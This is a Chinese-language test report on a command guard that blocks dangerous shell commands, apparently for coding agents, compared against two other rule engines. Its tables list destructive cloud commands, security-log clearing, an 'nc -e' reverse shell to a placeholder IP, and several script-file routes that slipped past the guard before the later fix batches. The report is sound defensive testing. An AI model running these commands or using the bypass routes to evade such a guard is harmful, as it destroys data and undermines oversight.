# Oracle 差分结果（2026-12-05）

## 环境

- `cc-safety-net` 2.9.1（MIT），官方 rulebooks：terraform 5 条 / aws 12 条 / gcloud 22 条 / azure 11 条。
- `dcg` 0.17.2（外部 oracle，未复制代码）；启用 cloud / infrastructure / containers / database / kubernetes / system / cicd / backup / apigateway / cdn / careful_company_running_windows 这些 pack 类别。
- 语料：`tests/adversarial/oracle-corpus.json`，66 条（六族 + 21 条绕过/对照）。
- 复现：`node scripts/oracle-diff.mjs --out tasks/orchestrator/oracle-diff-20261205/matrix.json`

## 汇总

`66 条 / GAP 16 / OVER 0 / ERROR 0`

| 族 | 总数 | 缺口 |
|---|---:|---:|
| cloud | 14 | 9 |
| services | 8 | 2 |
| forensics | 6 | 1 |
| process | 6 | 1 |
| release | 5 | 2 |
| fetch-exec | 6 | 1 |
| bypass | 21 | 0 |

## 16 条缺口（ag=allow，至少一个 oracle=deny）

| id | 命令 | oracle 依据 |
|---|---|---|
| cloud.terraform.destroy | `terraform destroy` | ccsn `custom.terraform/block-terraform-destroy`；dcg deny |
| cloud.terraform.apply-destroy | `terraform apply -destroy -auto-approve` | ccsn `block-terraform-apply-destroy`；dcg deny |
| cloud.terraform.state-rm | `terraform state rm aws_instance.web` | ccsn `block-terraform-state-rm`；dcg deny |
| cloud.aws.s3-rb | `aws s3 rb s3://my-bucket --force` | ccsn `block-aws-s3-rb`；dcg deny |
| cloud.aws.ec2-terminate | `aws ec2 terminate-instances --instance-ids …` | ccsn `block-aws-ec2-terminate-instances`；dcg deny |
| cloud.gcloud.projects-delete | `gcloud projects delete …` | ccsn `block-gcloud-projects-delete`；dcg deny |
| cloud.gcloud.compute-delete | `gcloud compute instances delete …` | ccsn `block-gcloud-compute-instances-delete`；dcg deny |
| cloud.az.group-delete | `az group delete --name … --yes` | ccsn `block-az-group-delete`；dcg deny |
| cloud.az.vm-delete | `az vm delete … --yes` | ccsn `block-az-vm-delete`；dcg deny |
| svc.sc-delete | `sc delete MyService` | dcg deny |
| svc.systemctl-disable | `systemctl disable nginx` | dcg deny |
| forensic.wevtutil-cl | `wevtutil cl Security` | dcg deny |
| process.killall | `killall -9 node` | dcg deny |
| release.npm-publish | `npm publish` | dcg deny |
| release.cargo-publish | `cargo publish` | dcg deny |
| fetch.nc-e | `nc -e cmd.exe 192.0.2.1 4444` | dcg deny |

只读对照全部三方 allow：`terraform plan`、`terraform plan -destroy`、`aws s3 ls`、`gcloud projects list`、`az group show`、`sc query`、`systemctl status`、`bcdedit /enum`、`reg query`、`wevtutil qe`、`Get-History`、`taskkill /?`、`ps aux`、`tasklist`、`npm view`、`npm pack --dry-run`、`curl -I`、`iwr -OutFile`。

## 绕过向量（本次重点）

已覆盖（AG deny）：

- `rm -rf`、`Remove-Item`、`[IO.File]::Delete`、`python -c os.remove`、`node -e unlinkSync`、`perl -e unlink`、`git clean -fdx`、`robocopy /MIR`、`-EncodedCommand`；
- `cmd /c del`、`cmd /c rd`、裸 `python x.py`（`os.remove`）、`pwsh -File x.ps1`（`.NET Delete`）、`SHFileOperationW`（无 UNDO）。

仍漏（AG allow）：

| 向量 | 原因（初步） |
|---|---|
| `C:/Python313/python.exe …/osremove.py` | `$rgInterp` 不认绝对路径解释器，脚本内容扫描未触发 |
| `node …/unlink.js`（`require('fs').unlinkSync`） | 脚本内容判据只认 `fs.unlinkSync` 字面，漏 `require('fs').` 形态 |
| `cmd /c …/del.cmd` | `cmd /c` 的路径捕获先拿到 `/c`，`.cmd` 内容不扫 |
| `cscript …/delete.vbs` | `cscript`/`wscript` 不在解释器候选，`FileSystemObject.Delete*` 无判据 |
| `perl …/unlink.pl` | `perl` 文件执行不在候选，`unlink` 只覆盖 `-e` 内联 |
| `python …/ntapi.py` | `SetFileInformationByHandle` / `FILE_DISPOSITION_INFO` 不在 API 族 |

对照：`SHFileOperationW + FOF_ALLOWUNDO`（符号形式）三方 allow，未被误伤。数字 `0x40` 形式仍会被 AG fail-closed 拒绝——这是安全方向的过拦，登记为已知残余。

## 下一步

1. 云与 IaC：按 cc-safety-net rulebook 的判据意图（命令路径 + 危险子命令 + dry-run 放行）移植进单源，保留 MIT 出处。
2. 系统服务 / 取证 / 进程 / 发布 / 取回执行：按 dcg 判定补单源与四副本，逐条带只读对照。
3. 绕过向量：修 `$rgInterp`、`.cmd/.vbs/.pl` 载体、`require('fs')` 与 `SetFileInformationByHandle`；四引擎同步、语料、回退证伪。
4. 每条规则落地后重跑本矩阵，缺口归零再合并。

## 2026-12-05 修复批次（差分反馈第 1 批）

`fix-matrix.json`：repo 引擎重跑 66 条，21 条绕过向量全部 AG deny、0 误伤；`FOF_ALLOWUNDO` 对照仍 allow。
剩余 16 条缺口不变，全部在六族（云 9 / 服务 2 / 取证 1 / 进程 1 / 发布 2 / 取回执行 1），下一批按 cc-safety-net rulebook 意图与 dcg 判定落地。

## 2026-12-05 云与 IaC 批次（差分反馈第 2 批）

`cloud-matrix.json`：cloud 族 gap 0（14 条里 9 条危险全 deny、只读全 allow）。
剩余 7 条：服务 2 / 取证 1 / 进程 1 / 发布 2 / 取回执行 1。

## 2026-12-05 剩余七族批次（差分反馈第 3 批）

`remaining-matrix.json`：66 条 **GAP 0 / OVER 0 / ERROR 0**。
六族（云 / 服务 / 取证 / 进程 / 发布 / 取回执行）与 21 条绕过向量全部符合预期。
